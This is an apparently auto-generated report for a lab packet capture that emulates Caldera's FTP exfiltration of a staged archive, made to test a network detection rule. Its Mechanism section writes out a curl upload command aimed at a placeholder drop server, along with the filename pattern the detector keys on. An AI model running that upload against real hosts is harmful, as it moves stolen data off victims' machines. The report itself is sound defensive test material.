# attack.pcap

<!-- Written by cyberlab 1.8.0 on 2026-12-05T20:40:26Z; regenerate with: cyberlab doc <lab> attack.pcap -->

Linux/sh: two STOR <yyyymmddHHMMSS>-exfil-<paw>-staged.tar.gz uploads, 226 replies; rule 340 fires | benign.pcap: LIST, RETR, two STOR of normal names; rule 340 stays silent.

| | |
|---|---|
| Mission | FTP exfiltration of a compressed archive as Caldera's stockpile ability d754878c does it, plus ordinary FTP uploads as benign |
| Standards | [T1048.003](https://attack.mitre.org/techniques/T1048/003/) |
| Lab | `mmt-g2-340-ftp-exfil` |
| Origin | **lab capture** |
| Created | 2026-12-05T20:40:25Z |
| Frames | 70 (ether, pcap) |
| Duration | 1.057313 second (first packet 2026-12-05 20:40:20.017412 UTC) |
| Size | 31754 bytes |
| SHA-256 | `6b1b1b8022ac4e9398ee692ff83f3516f9a570a0eacddbfc51bd79d838b65ba5` |
| Verification | PASS against `expect.json` |
| cyberlab | 1.8.0 |

## Who is who

**Attacker `172.27.0.2`** (lab service `generator`, built from `generator-image/`) attacks **Victim `172.27.0.1`** (lab service `victim`, built from `victim-image/`). The capture ran in the victim's network namespace: the trace shows the traffic as the victim saw it.

```mermaid
flowchart LR
  subgraph net["lab network: internal, no route out"]
    n0["Attacker<br/>172.27.0.2<br/>service generator<br/>built from generator-image/"]
    n1["Victim<br/>172.27.0.1<br/>service victim<br/>built from victim-image/"]
  end
  n0 -- "38 frames" --> n1
  n1 -- "32 frames" --> n0
  n1 -.- cap(["capture: tcpdump in the network namespace of service victim"])
  classDef attacker stroke:#d33,stroke-width:3px
  classDef victim stroke:#36c,stroke-width:3px
  class n0 attacker
  class n1 victim
```

| Role | Address | MAC | Lab service (image) | Frames sent | Frames received | Known from |
|---|---|---|---|---|---|---|
| Attacker | `172.27.0.2` | `da:03:f1:fd:ca:dc` | `generator` (built from `generator-image/`) | 38 | 32 | Docker, while the lab ran |
| Victim | `172.27.0.1` | `6e:55:5d:ff:be:26` | `victim` (built from `victim-image/`) | 32 | 38 | Docker, while the lab ran |

_The lab's `generator` service is the attacker and its `victim` service the victim: the generator is called the attacker only in attack traces (name starting with `attack`, or a `Traces:` line saying the rule fires). Docker assigns the addresses on each run._

## Standards

The public catalogue entries for what this mission reproduces (the brief's `Standards:` line), with the method the lab follows below them:

| Catalogue | ID | Name, and where the mapping comes from |
|---|---|---|
| ATT&CK technique | [T1048.003](https://attack.mitre.org/techniques/T1048/003/) | Exfiltration Over Unencrypted Non-C2 Protocol (attack.mitre.org, fetched 2026-12-05) |

The entries describe the attack of the whole mission. A benign or control trace does not show it: its description and *Mechanism* say what it shows instead.

**Method followed:** mitre/stockpile data/abilities/exfiltration/d754878c-17dd-46dc-891c-a993f8a10336.yml, linux sh command → run verbatim with curl

## What it contains

- **Protocol:** FTP over TCP 21 (passive data 30000-30010)
- **Made for:** mmt-rule-generator (issue #91 batch 2, writer mmt-G2): test_rule.sh --attack/--benign for rule 340, probe_attrs.sh on ftp.packet_request, ftp.packet_request_parameter
- **Mission scope:** FTP upload exfiltration (Caldera stockpile "Exfil Compressed Archive to FTP Server") against ProFTPD, for an mmt-security rule
- **Requested:** 2026-12-05: issue #91 batch 2, rule 340 → attack.pcap, benign.pcap

### Exchange

30 of 70 frames, in order (TCP SYN/ACK, FIN and ACK segments without payload left out), from `tshark -n`: dashed arrows are sent by the victim, solid ones by everyone else.

```mermaid
sequenceDiagram
  participant p0 as Attacker<br/>172.27.0.2
  participant p1 as Victim<br/>172.27.0.1
  p0->>p1: [1] 0.000 s TCP 44668 → 21 [SYN]
  p1-->>p0: [4] 0.001 s FTP Response: 220 ProFTPD Server (lab ftp) [172.27.0.1]
  p0->>p1: [6] 0.001 s FTP Request: USER caldera
  p1-->>p0: [8] 0.001 s FTP Response: 331 Password required for caldera
  p0->>p1: [9] 0.001 s FTP Request: PASS exfilpass
  p1-->>p0: [10] 0.026 s FTP Response: 230 User caldera logged in
  p0->>p1: [11] 0.026 s FTP Request: PWD
  p1-->>p0: [12] 0.026 s FTP Response: 257 #quot;/#quot; is the current directory
  p0->>p1: [13] 0.026 s FTP Request: EPSV
  p1-->>p0: [14] 0.026 s FTP Response: 229 Entering Extended Passive Mode (#124;#124;#124;300…
  p0->>p1: [15] 0.027 s TCP 44618 → 30009 [SYN]
  p0->>p1: [18] 0.027 s FTP Request: TYPE I
  p1-->>p0: [19] 0.027 s FTP Response: 200 Type set to I
  p0->>p1: [20] 0.027 s FTP Request: STOR 20261205204020-exfil-lmzfqw-staged.tar…
  p1-->>p0: [21] 0.031 s FTP Response: 150 Opening BINARY mode data connection fo…
  p0->>p1: [22] 0.032 s FTP-DATA FTP Data: 7240 bytes (EPASV) (TYPE I)
  p0->>p1: [24] 0.032 s FTP-DATA FTP Data: 5289 bytes (EPASV) (TYPE I)
  p1-->>p0: [29] 0.032 s FTP Response: 226 Transfer complete
  p0->>p1: [31] 0.032 s FTP Request: QUIT
  p1-->>p0: [32] 0.032 s FTP Response: 221 Goodbye.
  p0->>p1: [36] 1.041 s TCP 44674 → 21 [SYN]
  p1-->>p0: [39] 1.041 s FTP Response: 220 ProFTPD Server (lab ftp) [172.27.0.1]
  p0->>p1: [41] 1.042 s FTP Request: USER caldera
  p1-->>p0: [43] 1.042 s FTP Response: 331 Password required for caldera
  p0->>p1: [44] 1.042 s FTP Request: PASS exfilpass
  p1-->>p0: [45] 1.057 s FTP Response: 230 User caldera logged in
  p0->>p1: [46] 1.057 s FTP Request: PWD
  p1-->>p0: [47] 1.057 s FTP Response: 257 #quot;/#quot; is the current directory
  p0->>p1: [48] 1.057 s FTP Request: EPSV
  p1-->>p0: [49] 1.057 s FTP Response: 229 Entering Extended Passive Mode (#124;#124;#124;300…
  Note over p0,p1: 40 more frame(s) not drawn, 30 of them TCP SYN/ACK, FIN and ACK segments without payload
```

### Traffic over time

```mermaid
%%{init: {"themeVariables": {"xyChart": {"plotColorPalette": "#3b6fd1"}}}}%%
xychart-beta
  title "Frames per 0.05 s, all directions"
  x-axis "seconds since the first frame" ["0", "0.05", "0.1", "0.15", "0.2", "0.25", "0.3", "0.35", "0.4", "0.45", "0.5", "0.55", "0.6", "0.65", "0.7", "0.75", "0.8", "0.85", "0.9", "0.95", "1", "1.05"]
  y-axis "frames"
  bar [35, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 9, 26]
```

### Protocols

```mermaid
pie showData
  title Frames by protocol (the top layer of each frame)
  "TCP" : 34
  "FTP" : 32
  "FTP-DATA" : 4
```

<details>
<summary>tshark output: protocol hierarchy, conversations, first 40 packets</summary>

Protocol hierarchy (`tshark -qz io,phs`):

```text
eth                                      frames:70 bytes:30610
  ip                                     frames:70 bytes:30610
    tcp                                  frames:70 bytes:30610
      ftp                                frames:32 bytes:2980
        ftp.current-working-directory    frames:32 bytes:2980
      ftp-data                           frames:4 bytes:25322
        ftp-data.setup-frame             frames:4 bytes:25322
          ftp-data.setup-method          frames:4 bytes:25322
            ftp-data.command             frames:4 bytes:25322
(deeper layers omitted)
```

IPv4 conversations (1, `tshark -qz conv,ip`):

```text
                                               |       <-      | |       ->      | |     Total     |    Relative    |   Duration   |
                                               | Frames  Bytes | | Frames  Bytes | | Frames  Bytes |      Start     |              |
172.27.0.2           <-> 172.27.0.1                32 2806 bytes      38 27 kB          70 30 kB         0.000000000         1.0573
```

Packets (first 40 of 70) (`tshark -n -r attack.pcap`):

```text
    1   0.000000   172.27.0.2 → 172.27.0.1   TCP 74 44668 → 21 [SYN] Seq=0 Win=64240 Len=0 MSS=1460 SACK_PERM TSval=3199528444 TSecr=0 WS=1024
    2   0.000013   172.27.0.1 → 172.27.0.2   TCP 74 21 → 44668 [SYN, ACK] Seq=0 Ack=1 Win=65160 Len=0 MSS=1460 SACK_PERM TSval=1271877456 TSecr=3199528444 WS=1024
    3   0.000022   172.27.0.2 → 172.27.0.1   TCP 66 44668 → 21 [ACK] Seq=1 Ack=1 Win=64512 Len=0 TSval=3199528444 TSecr=1271877456
    4   0.000900   172.27.0.1 → 172.27.0.2   FTP 109 Response: 220 ProFTPD Server (lab ftp) [172.27.0.1]
    5   0.000913   172.27.0.2 → 172.27.0.1   TCP 66 44668 → 21 [ACK] Seq=1 Ack=44 Win=64512 Len=0 TSval=3199528445 TSecr=1271877457
    6   0.001084   172.27.0.2 → 172.27.0.1   FTP 80 Request: USER caldera
    7   0.001111   172.27.0.1 → 172.27.0.2   TCP 66 21 → 44668 [ACK] Seq=44 Ack=15 Win=65536 Len=0 TSval=1271877457 TSecr=3199528445
    8   0.001288   172.27.0.1 → 172.27.0.2   FTP 101 Response: 331 Password required for caldera
    9   0.001342   172.27.0.2 → 172.27.0.1   FTP 82 Request: PASS exfilpass
   10   0.026079   172.27.0.1 → 172.27.0.2   FTP 94 Response: 230 User caldera logged in
   11   0.026255   172.27.0.2 → 172.27.0.1   FTP 71 Request: PWD
   12   0.026290   172.27.0.1 → 172.27.0.2   FTP 100 Response: 257 "/" is the current directory
   13   0.026309   172.27.0.2 → 172.27.0.1   FTP 72 Request: EPSV
   14   0.026362   172.27.0.1 → 172.27.0.2   FTP 114 Response: 229 Entering Extended Passive Mode (|||30009|)
   15   0.026542   172.27.0.2 → 172.27.0.1   TCP 74 44618 → 30009 [SYN] Seq=0 Win=64240 Len=0 MSS=1460 SACK_PERM TSval=3199528471 TSecr=0 WS=1024
   16   0.026560   172.27.0.1 → 172.27.0.2   TCP 74 30009 → 44618 [SYN, ACK] Seq=0 Ack=1 Win=65160 Len=0 MSS=1460 SACK_PERM TSval=1271877483 TSecr=3199528471 WS=1024
   17   0.026570   172.27.0.2 → 172.27.0.1   TCP 66 44618 → 30009 [ACK] Seq=1 Ack=1 Win=64512 Len=0 TSval=3199528471 TSecr=1271877483
   18   0.026588   172.27.0.2 → 172.27.0.1   FTP 74 Request: TYPE I
   19   0.026605   172.27.0.1 → 172.27.0.2   FTP 85 Response: 200 Type set to I
   20   0.026626   172.27.0.2 → 172.27.0.1   FTP 114 Request: STOR 20261205204020-exfil-lmzfqw-staged.tar.gz
   21   0.031450   172.27.0.1 → 172.27.0.2   FTP 153 Response: 150 Opening BINARY mode data connection for 20261205204020-exfil-lmzfqw-staged.tar.gz
   22   0.031622   172.27.0.2 → 172.27.0.1   FTP-DATA 7306 FTP Data: 7240 bytes (EPASV) (TYPE I)
   23   0.031632   172.27.0.1 → 172.27.0.2   TCP 66 30009 → 44618 [ACK] Seq=1 Ack=7241 Win=79872 Len=0 TSval=1271877488 TSecr=3199528476
   24   0.031640   172.27.0.2 → 172.27.0.1   FTP-DATA 5355 FTP Data: 5289 bytes (EPASV) (TYPE I)
   25   0.031641   172.27.0.1 → 172.27.0.2   TCP 66 30009 → 44618 [ACK] Seq=1 Ack=12530 Win=91136 Len=0 TSval=1271877488 TSecr=3199528476
   26   0.031652   172.27.0.2 → 172.27.0.1   TCP 66 44618 → 30009 [FIN, ACK] Seq=12530 Ack=1 Win=64512 Len=0 TSval=3199528476 TSecr=1271877488
   27   0.031668   172.27.0.1 → 172.27.0.2   TCP 66 30009 → 44618 [FIN, ACK] Seq=1 Ack=12531 Win=91136 Len=0 TSval=1271877488 TSecr=3199528476
   28   0.031678   172.27.0.2 → 172.27.0.1   TCP 66 44618 → 30009 [ACK] Seq=12531 Ack=2 Win=64512 Len=0 TSval=3199528476 TSecr=1271877488
   29   0.031709   172.27.0.1 → 172.27.0.2   FTP 89 Response: 226 Transfer complete
   30   0.031717   172.27.0.2 → 172.27.0.1   TCP 66 44668 → 21 [ACK] Seq=98 Ack=318 Win=64512 Len=0 TSval=3199528476 TSecr=1271877488
   31   0.031797   172.27.0.2 → 172.27.0.1   FTP 72 Request: QUIT
   32   0.031814   172.27.0.1 → 172.27.0.2   FTP 80 Response: 221 Goodbye.
   33   0.031823   172.27.0.2 → 172.27.0.1   TCP 66 44668 → 21 [FIN, ACK] Seq=104 Ack=332 Win=64512 Len=0 TSval=3199528476 TSecr=1271877488
   34   0.031832   172.27.0.1 → 172.27.0.2   TCP 66 21 → 44668 [FIN, ACK] Seq=332 Ack=105 Win=65536 Len=0 TSval=1271877488 TSecr=3199528476
   35   0.031837   172.27.0.2 → 172.27.0.1   TCP 66 44668 → 21 [ACK] Seq=105 Ack=333 Win=64512 Len=0 TSval=3199528476 TSecr=1271877488
   36   1.040668   172.27.0.2 → 172.27.0.1   TCP 74 44674 → 21 [SYN] Seq=0 Win=64240 Len=0 MSS=1460 SACK_PERM TSval=3199529485 TSecr=0 WS=1024
   37   1.040685   172.27.0.1 → 172.27.0.2   TCP 74 21 → 44674 [SYN, ACK] Seq=0 Ack=1 Win=65160 Len=0 MSS=1460 SACK_PERM TSval=1271878497 TSecr=3199529485 WS=1024
   38   1.040694   172.27.0.2 → 172.27.0.1   TCP 66 44674 → 21 [ACK] Seq=1 Ack=1 Win=64512 Len=0 TSval=3199529485 TSecr=1271878497
   39   1.041485   172.27.0.1 → 172.27.0.2   FTP 109 Response: 220 ProFTPD Server (lab ftp) [172.27.0.1]
   40   1.041517   172.27.0.2 → 172.27.0.1   TCP 66 44674 → 21 [ACK] Seq=1 Ack=44 Win=64512 Len=0 TSval=3199529486 TSecr=1271878498
… 30 more
```

</details>

## Mechanism: Caldera "Exfil Compressed Archive to FTP Server" (T1048.003)

**Who is who:** the attacker is the lab's `generator` service, a Caldera agent stand-in that runs the ability's shell command (curl); the victim is the `victim` service, an FTP server (ProFTPD) standing in for the adversary's drop server. Docker gives them new addresses on every run: each trace's document opens with them.

```mermaid
sequenceDiagram
  participant A as Agent host (curl)
  participant F as FTP server (ProFTPD, TCP 21)
  A->>F: USER caldera / PASS
  F-->>A: 230 logged in
  A->>F: EPSV
  F-->>A: 229 passive port
  A->>F: STOR 20261205HHMMSS-exfil-<paw>-staged.tar.gz
  A->>F: archive bytes on the data connection
  F-->>A: 226 Transfer complete
```

Caldera's Advanced Thief adversaries stage files, compress them, then run this ability. Its linux command is `curl -T <archive> ftp://<server>/$RemoteName` where RemoteName is `$(date '+%Y%m%d%H%M%S')-exfil-<paw>-<basename>`; the Windows command uploads the same name with FtpWebRequest. A detector keys on the FTP STOR command whose argument holds `-exfil-` after a 14-digit timestamp.

### In this trace

```mermaid
sequenceDiagram
  participant A as generator (curl)
  participant F as victim (ProFTPD)
  loop 2 operations
    A->>F: STOR <ts>-exfil-<paw>-staged.tar.gz
    F-->>A: 226
  end
```

### References

- [T1048.003 Exfiltration Over Unencrypted Non-C2 Protocol](https://attack.mitre.org/techniques/T1048/003/)
- [Caldera stockpile ability d754878c](https://github.com/mitre/stockpile/blob/master/data/abilities/exfiltration/d754878c-17dd-46dc-891c-a993f8a10336.yml)

## What was checked

Expectations in `expect.json` (written from the mission before the trace was generated):

```json
[
  {"filter": "ftp.request.command == \"STOR\"", "min": 2, "claim": "stockpile d754878c: curl -T uploads the staged archive with STOR"},
  {"filter": "ftp.request.arg contains \"-exfil-\"", "min": 2, "claim": "remote name <yyyymmddHHMMSS>-exfil-<paw>-<basename>"},
  {"filter": "ftp.response.code == 226", "min": 2, "claim": "transfer complete"},
  {"filter": "ftp", "min": 1, "endpoints": 2}
]
```

Result of the last `cyberlab verify` (`out/verify.json`): **PASS**

- PASS link type ether (Ethernet, Linux cooked or raw IP)
- PASS 70 frames (1..10000)
- PASS 'ftp.request.command == "STOR"' matches 2 frame(s), expected 2..∞ [claim: stockpile d754878c: curl -T uploads the staged archive with STOR]
- PASS 'ftp.request.arg contains "-exfil-"' matches 2 frame(s), expected 2..∞ [claim: remote name <yyyymmddHHMMSS>-exfil-<paw>-<basename>]
- PASS 'ftp.response.code == 226' matches 2 frame(s), expected 2..∞ [claim: transfer complete]
- PASS 'ftp' matches 32 frame(s), expected 1..∞; 2 distinct source(s), expected >= 2

Lab checks at generation: isolation policy, running-lab isolation and teardown passed; the generator exited 0; tcpdump dropped 0 packet(s).

## How it was generated

```mermaid
flowchart LR
  s0["cyberlab run, mode attack"]
  s1["isolation policy checked#59; lab up on an internal network"]
  s2["generator sends the traffic#59; tcpdump captures it in the victim's namespace"]
  s3[("out/attack.pcap, 0 packets dropped")]
  s4["teardown checked: nothing left"]
  s5["verify against expect.json: 6 checks, PASS"]
  s6["out/attack.md"]
  s0 --> s1 --> s2 --> s3 --> s4 --> s5 --> s6
```

- **Generator:** lab — real curl and a real FTP server
- **Server/client:** ProFTPD (debian 12 package) built from debian:12-slim@sha256:e67eeead736ff7bbe258ef088bff683635c561b1fcfefad0806c1df4ab49ce0e; curl (debian 12 package) on the same base
- **Command:** `cyberlab run <lab> attack`
- **Environment:** `MODE=attack`, `PCAP=attack`, `CYBERLAB_TIMEOUT=600`

Lab services (resolved `docker-compose.yml` for this mode; one internal network, no published ports):

| Service | Image or build | Runs |
|---|---|---|
| capture | `cyberlab/tools:local` | `tcpdump -Z root -i eth0 -B 32768 --immediate-mode -U -w /cap/attack.pcap tcp` (network of `service:victim`) |
| generator | built from `generator-image/Dockerfile` | `sh /lab/gen.sh victim attack` |
| victim | built from `victim-image/Dockerfile` | the image's default command |

Images at generation:

| Image | Image ID | Registry digest | Platform |
|---|---|---|---|
| `cyberlab/tools:local` | `sha256:38d34b50f18b` | built locally (rebuild it from its Dockerfile) | linux/arm64 |
| `cyberlab-mmt-g2-340-ftp-exfil-victim:latest` | `sha256:579f412f7669` | built locally (rebuild it from its Dockerfile) | linux/arm64 |
| `cyberlab-mmt-g2-340-ftp-exfil-generator:latest` | `sha256:7fcf8500ed0d` | built locally (rebuild it from its Dockerfile) | linux/arm64 |
| base `debian:12-slim@sha256:e67eeead736ff7bbe258ef088bff683635c561b1fcfefad0806c1df4ab49ce0e` | `sha256:c59f6dfd2656` | `debian@sha256:e67eeead736ff7bbe258ef088bff683635c561b1fcfefad0806c1df4ab49ce0e` | linux/arm64/v8 |

- **Tools image:** `cyberlab/tools:local` `sha256:38d34b50f18b` (TShark (Wireshark) 4.2.5 (Git commit 798e06a0f7be); tcpdump version 4.99.4; Python 3.12.13)
- **Host:** Docker 29.2.1 on linux/aarch64

Lab input files (recorded at generation; paths relative to the lab directory):

| File | SHA-256 | Now |
|---|---|---|
| [`docker-compose.yml`](../docker-compose.yml) | `9d239a1cb944fb05…` | same |
| [`gen.sh`](../gen.sh) | `b3f61758b4caea7f…` | same |
| [`generator-image/Dockerfile`](../generator-image/Dockerfile) | `e640f4ddbb4d21d9…` | same |
| [`victim-image/Dockerfile`](../victim-image/Dockerfile) | `f269f4477cab2b23…` | same |
| [`victim-image/proftpd.conf`](../victim-image/proftpd.conf) | `30ff54ee6b3ecdd3…` | same |

Generator output (last 10 lines of [`attack.generator.log`](attack.generator.log)):

```text
  % Total    % Received % Xferd  Average Speed   Time    Time     Time  Current
                                 Dload  Upload   Total   Spent    Left  Speed

  0     0    0     0    0     0      0      0 --:--:-- --:--:-- --:--:--     0
100 12529    0     0  100 12529      0   377k --:--:-- --:--:-- --:--:--  382k
  % Total    % Received % Xferd  Average Speed   Time    Time     Time  Current
                                 Dload  Upload   Total   Spent    Left  Speed

  0     0    0     0    0     0      0      0 --:--:-- --:--:-- --:--:--     0
100 12529    0     0  100 12529      0   712k --:--:-- --:--:-- --:--:--  719k
```

## How to reproduce

1. Install Docker with Compose v2 and the cyberlab skill (version 1.8.0) from https://github.com/montimage-projects/cyberlab, then build its tools image: `cyberlab build`.
2. Copy this lab directory (`mmt-g2-340-ftp-exfil`) with the input files listed above; check their sha256. `mission.md` and `expect.json` come with it.
3. Run `cyberlab run <lab-dir> attack` with the copy as `<lab-dir>`. It regenerates `out/attack.pcap` and verifies it against `expect.json`; it ends with `RESULT PASS` when the new trace shows what this one shows.

**What "the same" means for a lab capture.** A rerun gives an equivalent trace, not the same file: timestamps, TCP initial sequence numbers, client ports, the addresses Docker assigns (addresses pinned in `docker-compose.yml` stay the same) and the server's own timing change on every run, so the sha256 will differ. The rerun is equivalent when the expectations above pass and the packet list shows the same exchange (same messages, same order, same counts).

To get closer to the original:

- Use the same image versions. Pull by the registry digests in *Images at generation* (`image: name@sha256:…`) instead of a tag that may have moved.
- Built images (`build:`) are rebuilt from their Dockerfiles. Packages installed without a version (apk, apt, pip) can resolve to newer releases: pin them, or reuse the base image digests above.
- Run on the same CPU architecture: arm64 and amd64 hosts pull different image variants.
